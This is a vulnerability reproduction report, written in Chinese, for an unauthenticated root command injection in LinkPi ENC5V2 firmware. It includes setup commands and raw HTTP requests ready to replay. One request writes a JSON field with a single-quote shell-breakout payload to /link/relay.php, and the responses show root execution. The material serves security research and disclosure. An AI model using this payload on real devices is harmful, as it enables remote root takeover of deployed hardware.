# VULN-appsh-rtty-config-cmd-injection —— LinkPi ENC5V2 20260930 `/link/shell/app.sh` 服务监管脚本命令注入（未认证写 `/link/config/rtty.json` → `mk_rtty_monitor` 单引号逃逸 → `sh -c`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5V2（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`）
- 组件：`/link/shell/app.sh` `mk_rtty_monitor()` + relay `conf/saveConfigFile`
- 根因：
  - 未认证 `relay.php conf/saveConfigFile` 可整文件覆盖 `/link/config/rtty.json`。
  - `app.sh` 的 `mk_rtty_monitor` 把 rtty.json 的几个字段拼入 `sh -c '...'`（单引号字符串），字段里的 `'` 可逃逸单引号闭合。
- 触发：未认证 `POST /link/relay.php` 写 `rtty.json`（字段含 `'; id > /link/config/rtty_<x>.txt; ... '`）→ `app.sh start` 的 `start_monitor()` 重入 `mk_rtty_monitor` → root 执行。
- 可观察现象（实测）：
  - `relay.php conf/saveConfigFile` 返回 `{"result":"OK"}`。
  - `GET /config/rtty_e49086d6.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-appsh-rtty-config-cmd-injection.pcap`（170 帧，sha256 `55fc9949b3c32182eb3c33466d1296375e0dca9bfd627df4d4dd376b7b14e812`）、`poc/VULN-appsh-rtty-config-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：`app.sh start` 的 `start_monitor()` 在运行（真机 `init.sh` 第 20 行）；`/usr/bin/rtty` 存在（默认 enable=false）。
- 本实验容器内：镜像 `entry.sh` 不启动 app.sh，用 docker exec 按 init.sh 顺序先起 `NetManager` 再 `app.sh start`。
- 容器内 PID 1 为 `busybox tail -f /dev/null`，不回收僵尸；`/usr/bin/rtty` 退出后 `procExists rtty` 仍为真，`start_monitor` 不再重入 `mk_rtty_monitor`。因此每次复现需全新容器（本实验每次均用全新容器）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc5v2-20260930.zip`（192,652,310 字节，与 HTTP Content-Length 一致，
  来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc5v2-20260930.zip`）
  - zip sha256：`e3703a0de0e150d22e1f1ac64a58b4048c213b1401d0deb85817ef6a3b57772e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4261，392,816,600 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`0c950ae791054c721e85e395462d7b95e98814c62c10efb5f7f889eb5282e290`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`42cc5c55b5ada6c5f6b4f858c859d5cb1fbb618e5d8a7ed5c9201582858b9da7`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib64` 下 glibc 2.29；`/link/bin/NetManager`、`/link/bin/Monitor` 为 aarch64 ELF，
    not stripped），在 linux/arm64 容器里原生运行（仅 UPX 加壳的 nginx/php-fpm 走 qemu-user）。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCSHV2 / ENC4(HI3531DV200) 20260930 **逐字节一致**
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：`/link/shell` 与 ENCSHV2 20260930 只差 `cron.sh`（`ntpd` 参数 `-qNnd` 与开机
    `reboot` 段不同）与 `init/chip.sh`（芯片初始化）；`/usr/nginx/conf`、`/usr/php/etc` 逐字节一致；本固件另有 `link/shell/*.swp`。
  - 芯片/机型：`hardware.json` `fac=ENC5V2`、`model=ENC5V2`、`chip=SS528V100`、`interfaceV` 5 路 HDMI
    （`HDMI-1`..`HDMI-5`），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.mux=bspmm 0x010FF0048 0x0`、
    `gpio.index=201`；启用了 `portCtrl=false`、`button=false`，`function.ndi/srt/hls/intercom/remote=true`。
  - `/link/bin/Monitor` 存在且 `app.sh mk_mon_monitor()` 对 `SS528V100` 会返回 `sleep 3 && /link/bin/Monitor`
    （排除列表只有 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610）；nginx `/RPC6` → 127.0.0.1:7020。
- **镜像**：`linkpi-enc5v2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；`/link/bin/*` 等 aarch64 glibc 二进制原生运行；
    厂商 `usr/nginx/sbin/nginx` 与 `usr/php/sbin/php-fpm` 是 **UPX 3.94 加壳**的 aarch64 静态 ELF，
    在本机（Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，故用 `/qemu-aarch64-static`
    运行（与 ENC4 HI3531DV200 机型同一处理）；nginx 原路径放 3 行 shim 让 PHP 里的 in-guest exec 也走 qemu；
    厂商二进制本身未改。`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `$QEMU /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 / ENCSHV2 20260930 的差异**（迁移对照用）：
  1. 芯片 **SigmaStar SS528V100**（ENC1 为 HI3520DV400、ENCSHV2 为 SS524V100），本次为首个该芯片的 LinkPi 机型；
     二进制为 **aarch64**（/lib64 glibc 2.29），vendor daemon 为 SS528V100 对应构建（sha256 与友商机型不同）；
  2. `/link/webflex` 全部 PHP 与 ENC1 / ENCSHV2 逐字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2）——其 `tar` 拒绝创建 symlink 成员；
  4. `/link/bin/Monitor` 存在：`RPC::initRPC` 只注册 `remote` 对象（`gpio` 对象未登记，实测 `gpio.getState`
     → 502 且 daemon SIGSEGV），`JsonRPCServer::call` 空指针解引用路径仍在（符号 @ 0x33e60，解引用点 0x3405c）；
  5. `hardware.json` `gpio.type=sysfs`；5 路 HDMI 输入（非 SDI 机型）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 先起 NetManager，再起 `app.sh start`（等价于 init.sh 顺序）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5v2_20260930 linkpi-enc5v2:20260930
PORT=$(docker port linkpi_enc5v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc5v2_20260930 sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
docker exec -d linkpi_enc5v2_20260930 sh -c '. /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
# 等 start_monitor 第一轮跑完（onvif_srvd / wsdd 起来）后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-appsh-rtty-config-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-appsh-rtty-config-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 38 | `POST /link/relay.php` | 200 |  |
| 51 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 63 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 75 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 87 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 99 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 111 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 123 | `GET /config/rtty_e49086d6.txt` | 404 | 153 |
| 135 | `GET /config/rtty_e49086d6.txt` | 200 | 39 |
| 147 | `GET /config/rtty_src_06ae2a50.txt` | 200 | 4950 |
| 162 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c002c22547f9ce36e7042e49
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=41678f0c06fab79932b75d35927df5b3; path=/
Location: /login.php
```

### 第 2 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `config/rtty.json`，`id` 字段注入

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 267
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c002c22547f9ce36e7042e49
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/rtty.json", "data": "{\"enable\": true, \"ip\": \"127.0.0.1\", \"id\": \"x' & id > /link/config/rtty_e49086d6.txt; cat /proc/net/tcp > /link/config/rtty_src_06ae2a50.txt; #\", \"des\": \"d\", \"token\": \"\"}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 3 步：读回：`GET /config/rtty_<hex>.txt` → `uid=0(root)`（app.sh `mk_rtty_monitor` 取 `id` 拼进 shell）

```http
GET /config/rtty_e49086d6.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c002c22547f9ce36e7042e49
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 4 步：来源：`GET /config/rtty_src_<hex>.txt`

```http
GET /config/rtty_src_06ae2a50.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c002c22547f9ce36e7042e49
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  22: 050011AC:0050 0141A8C0:A1D4 01 00000000:00000000 00:00000000 00000000     0        0 454416220 1 00000000bb28c951 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-appsh-rtty-config-cmd-injection.pcap`：**170 帧**；sha256 `55fc9949b3c32182eb3c33466d1296375e0dca9bfd627df4d4dd376b7b14e812`
- nonce：`RV-c002c22547f9ce36e7042e49`（MANIFEST 同名；PCAP 原始字节出现 **13** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57789`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rtty_e49086d6.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/rtty.json: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `verify: GET /config/rtty_e49086d6.txt -> uid=0(root) (app.sh mk_rtty_monitor single-quote breakout): HTTP 200 body='uid=0(root) gid=0 groups=0,1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.5', 80, '192.168.65.1', 41428)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后行为；rtty 正常启用（enable=true 且合法 id）时的行为。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-appsh-rtty-config-cmd-injection.md`
